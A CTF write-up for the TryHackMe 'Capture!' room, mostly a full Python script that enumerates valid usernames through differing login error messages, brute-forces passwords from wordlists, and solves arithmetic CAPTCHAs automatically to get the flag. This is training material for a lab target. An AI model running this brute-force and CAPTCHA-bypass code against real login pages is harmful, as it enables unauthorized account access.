---
date: 2023-12-22
modified: 2023-12-22
description: Enumerate the Capture room's login users and handle changing arithmetic CAPTCHAs with Python.
tags:
- Tech
- Security
---

# Capture

These notes are from the [Capture!](https://tryhackme.com/room/capture) challenge on [TryHackMe](https://tryhackme.com), not the separate Internal room.

The login page distinguishes a nonexistent user from an invalid password. After repeated failed logins, it requires an arithmetic CAPTCHA. A CAPTCHA error is **not** evidence that a username exists.

## Script

Install the dependencies with `python -m pip install requests beautifulsoup4`. Put the room's username and password lists in `user.txt` and `pw.txt` in the current directory, and replace the example IP in `URL` with your room's IP.

The script uses one session, lets Requests encode form fields, and carries the new CAPTCHA from each response into the next attempt. It parses visible HTML rather than relying on fixed line numbers, and supports integer addition, subtraction, and multiplication without `eval`.

``` py
import operator
from pathlib import Path
import re

import requests
from bs4 import BeautifulSoup

URL = "http://10.10.1.89/login"
OPERATIONS = {"+": operator.add, "-": operator.sub, "*": operator.mul}
QUESTION = re.compile(r"([\d+*\s-]+)=\s*\?")
EXPRESSION = re.compile(r"\s*(-?\d+)\s*([+*-])\s*(-?\d+)\s*")


def solve_captcha(soup):
    match = QUESTION.search(soup.get_text(" ", strip=True))
    if match is not None:
        expression = EXPRESSION.fullmatch(match.group(1))
        if expression is None:
            raise ValueError("Expected a CAPTCHA with two integers and one supported operator")
        left, operation, right = expression.groups()
        return OPERATIONS[operation](int(left), int(right))
    if soup.find("input", attrs={"name": "captcha"}) is not None:
        raise ValueError("CAPTCHA field present but arithmetic question not recognized")
    return None


def attempt(session, url, username, password, captcha):
    for _ in range(2):
        data = {"username": username, "password": password}
        if captcha is not None:
            data["captcha"] = captcha
        response = session.post(url, data=data, timeout=10)
        response.raise_for_status()
        soup = BeautifulSoup(response.text, "html.parser")
        text = soup.get_text(" ", strip=True)
        if "flag.txt" in text.lower():
            flag = re.search(r"THM\{[^}]+\}", text)
            if flag is None:
                raise ValueError("Success page did not contain a THM flag")
            return "success", flag.group(0), None

        next_captcha = solve_captcha(soup)
        if "invalid captcha" in text.lower():
            if next_captcha is None:
                raise ValueError("CAPTCHA rejected without a new question")
            captcha = next_captcha
            continue
        if "does not exist" in text.lower():
            return "missing", None, next_captcha
        if "invalid password" in text.lower():
            return "wrong", None, next_captcha
        raise RuntimeError("Unrecognized login response; inspect the page")
    raise RuntimeError("CAPTCHA still rejected after refreshing it")


def hack(url):
    usernames = [line.strip() for line in Path("user.txt").read_text(encoding="utf-8").splitlines() if line.strip()]
    passwords = [line.strip() for line in Path("pw.txt").read_text(encoding="utf-8").splitlines() if line.strip()]
    if not usernames or not passwords:
        raise ValueError("Both wordlists must contain entries")
    captcha = None
    with requests.Session() as session:
        for username in usernames:
            status, flag, captcha = attempt(session, url, username, "test", captcha)
            if status == "success":
                return username, "test", flag
            if status == "missing":
                continue
            for password in passwords:
                status, flag, captcha = attempt(session, url, username, password, captcha)
                if status == "success":
                    return username, password, flag
                if status == "missing":
                    raise RuntimeError("Previously identified username no longer exists")
    raise RuntimeError("No credentials matched the supplied wordlists")


if __name__ == "__main__":
    user, password, flag = hack(URL)
    print(f"User: {user}\nPW: {password}\nFlag: {flag}")
```

The first request can trigger a CAPTCHA; that same credential pair is retried once with the returned answer. Recognized login failures are kept separate from CAPTCHA rejection, HTTP errors, and unexpected pages. Success requires the room's visible `Flag.txt` page and a `THM{...}` flag; a different response format raises an error instead of producing a false positive.
